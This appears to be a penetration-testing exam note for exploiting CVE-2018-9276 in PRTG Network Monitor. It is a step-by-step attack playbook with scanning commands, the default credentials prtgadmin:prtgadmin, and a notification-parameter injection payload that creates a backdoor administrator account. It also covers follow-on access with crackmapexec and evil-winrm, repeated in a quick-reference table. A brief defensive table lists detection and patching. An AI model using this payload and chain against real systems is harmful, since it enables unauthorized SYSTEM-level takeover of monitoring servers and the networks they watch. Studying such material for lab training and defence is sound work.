# 📈 PRTG
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

 PRTG Network Monitor Attacks

> [!TLDR]
> **WHEN:** Targeting PRTG Network Monitor (versions < 18.2.39) with valid credentials.
>
> **FLOW:** AUTHENTICATE → CREATE MALICIOUS NOTIFICATION → INJECT PAYLOAD → TRIGGER EXECUTION → RCE
>
> **PRIMARY CHECKS:** `nmap -A`, PRTG version `< 18.2.39`, "Execute Program" notification settings
>
> **GOAL:** Achieve authenticated Remote Code Execution (RCE) via command injection in the notification system parameters, leading to full system compromise.

---

## 🎯 OBJECTIVE

Exploit CVE-2018-9276, an authenticated command injection vulnerability in Paessler PRTG Network Monitor. By manipulating the parameters of a custom "Execute Program" notification, attackers can chain PowerShell commands to create administrative accounts or execute arbitrary payloads with `SYSTEM` privileges.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive service and version detection
nmap -A -Pn -p 80,443,8080 172.16.5.25

# Look for PRTG specific banners
nmap -sV -p 8080 172.16.5.25 | grep -i "prtg"
```

## Manual

### Version Identification
```bash
# Check HTTP headers or login page source
curl -I http://172.16.5.25:8080/
# Look for: Server: PRTG/18.1.37.13946
```

> [!CHECK]  
> **Look for:**
> - PRTG versions **18.2.38** and below are vulnerable to CVE-2018-9276.
> - Valid credentials (e.g., default `prtgadmin:prtgadmin` or leaked credentials).

---

# 🧭 02 — DECISION TREE

```text
                     PRTG IDENTIFIED (< 18.2.39)
                          │
                          ▼
                 Obtain Valid Credentials
                 (Default, Leaked, or Brute-Force)
                          │
                          ▼
                 Navigate to Notifications
                 (Setup → Account Settings → Notifications)
                          │
                          ▼
                 Create New Notification
                 (Enable "Execute Program")
                          │
                          ▼
                 Inject Payload in Parameters
                 (e.g., ; net user ... /add)
                          │
                          ▼
                 Trigger via "Test" Button
                          │
                          ▼
                 Verify RCE / Admin Access
```

---

# 💥 03 — EXPLOITATION

## Attack Vector — Notification Parameter Injection

> [!WHEN]  
> You have authenticated access to the PRTG web interface and the version is vulnerable.

### CHECK
Verify the "Execute Program" feature is available in the notification settings.

### EXPLOIT
**Step 1: Navigate to Notification Settings**
1. Log in to the PRTG web interface.
2. Go to **Setup** → **Account Settings** → **Notifications**.
3. Click **Add New Notification**.

**Step 2: Configure Malicious Notification**
- **Name:** `Malicious_Notification` (or any benign name).
- **Check:** "Execute Program".
- **Program File:** Select `Demo exe notification - outfile.ps1` from the dropdown.
- **Parameter:** Inject the command chain.
  ```text
  test.txt;net user pwned Pwn3d_by_PRTG! /add;net localgroup administrators pwned /add
  ```

**Step 3: Trigger Execution**
- Click the **Test** button at the bottom of the notification configuration page.
- The PRTG server will execute the `Demo exe notification - outfile.ps1` script, appending your injected parameters, resulting in command execution.

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# 1. Verify the new user was created and added to Administrators
crackmapexec smb 172.16.5.25 -u pwned -p 'Pwn3d_by_PRTG!'
# Expected: (Pwn3d!) indicating successful authentication and admin rights.

# 2. Establish interactive shell
evil-winrm -i 172.16.5.25 -u pwned -p 'Pwn3d_by_PRTG!'

# 3. Retrieve the flag
type C:\Users\Administrator\Desktop\flag.txt
```

> [!SUCCESS]  
> Command injection is confirmed, a new administrative user is established, and interactive access to the target is achieved.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving backdoor accounts and malicious notifications is a major forensic artifact.

### Action
```powershell
# 1. Remove the backdoor user (via Evil-WinRM or GUI)
net user pwned /delete

# 2. Delete the malicious notification via the PRTG Web Interface
# Setup → Account Settings → Notifications → Select "Malicious_Notification" → Delete
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PRTG EXPLOITATION CHAIN
│
├── 1. Identify PRTG Version (< 18.2.39)
├── 2. Authenticate (prtgadmin / leaked creds)
├── 3. Setup → Account Settings → Notifications → Add New
├── 4. Enable "Execute Program" → File: Demo exe notification - outfile.ps1
├── 5. Parameter: test.txt; <MALICIOUS_COMMAND>
├── 6. Click "Test" to trigger
└── 7. Verify via crackmapexec / evil-winrm → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Action |
|---|---|
| Version Detection | `nmap -A -p 8080 172.16.5.25 \| grep -i prtg` |
| Default Creds | `prtgadmin:prtgadmin` |
| Injection Payload | `test.txt;net user pwned Pwn3d_by_PRTG! /add;net localgroup administrators pwned /add` |
| Verify Access | `crackmapexec smb 172.16.5.25 -u pwned -p 'Pwn3d_by_PRTG!'` |
| Interactive Shell | `evil-winrm -i 172.16.5.25 -u pwned -p 'Pwn3d_by_PRTG!'` |
| Cleanup User | `net user pwned /delete` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Command Injection | Unusual child processes spawned by `PRTG Server.exe` or `powershell.exe` | **Patch:** Upgrade to PRTG 18.2.39 or later. |
| Authenticated Access | Logins from unusual IPs or at unusual hours | Enforce MFA; Restrict PRTG web interface to internal management VLANs. |
| Notification Abuse | Creation of new "Execute Program" notifications | Monitor PRTG audit logs for notification configuration changes. |
| Parameter Sanitization | N/A (Vulnerability root cause) | Input validation and strict allow-listing of notification parameters (fixed in patched versions). |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Monitoring tools are high-value targets.** PRTG runs with high privileges to monitor the entire network, making it a prime candidate for lateral movement. The notification system's "Execute Program" feature is a classic example of dangerous functionality that, when combined with poor input sanitization, leads directly to `SYSTEM` compromise. Always check the version and test notification parameters first.

> [!TLDR]  
> **1. Auth to PRTG → 2. Create Notification → 3. "Execute Program" → 4. Inject `;` payload in Parameters → 5. Click Test → 6. Verify & Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

